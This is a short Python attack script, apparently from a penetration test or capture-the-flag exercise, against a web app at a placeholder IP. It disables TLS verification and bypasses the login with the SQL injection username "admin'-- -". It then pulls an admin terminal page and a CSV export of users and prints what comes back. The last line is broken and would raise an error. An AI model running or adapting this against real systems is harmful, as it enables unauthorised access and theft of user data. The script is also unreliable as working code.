import urllib.request,urllib.parse,ssl,re,http.cookiejar
U="https://<TARGET_IP>"
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
cj=http.cookiejar.CookieJar()
op=urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx),urllib.request.HTTPCookieProcessor(cj))
op.open(U+"/login.php",urllib.parse.urlencode({"username":"admin'-- -","password":"x"}).encode(),timeout=20)
for path in ["/admin/terminal.php","/export.php?type=users&format=csv"]:
    b=op.open(U+path,timeout=20).read().decode(errors="replace")
    txt=re.sub(r"<[^>]+>"," ",b); txt=re.sub(r"[ \t]+"," ",txt)
    print("######## %s (len %d) ########"%(path,len(b)))
    # print meaningful lines
    for line in txt.splitlines():
        s=line.strip()
        if s and not re.match(r"^(PeakBoard|Main|Dashboard|Announcements|Documents|Directory|Knowledge|Calendar|Tools|Tickets|Reports|Upload|Account|Activity|Settings|Profile|Sign Out|v2\.4\.1|P|A|Alex Martinez|Mountain IT)$",s):
            print(s)
    print()
    # also grep forms/inputs/js hints
    for m in re.findall(r'(name="[^"]+"|action="[^"]+"|id="[^"]+"|cmd|serialize|unserialize|token|key_id|debug|base64)',b):
        pass
    print("FORMS:",set(re.findall(r'<(?:form|input|textarea|button)[^>]*>',b))[:0] or "")
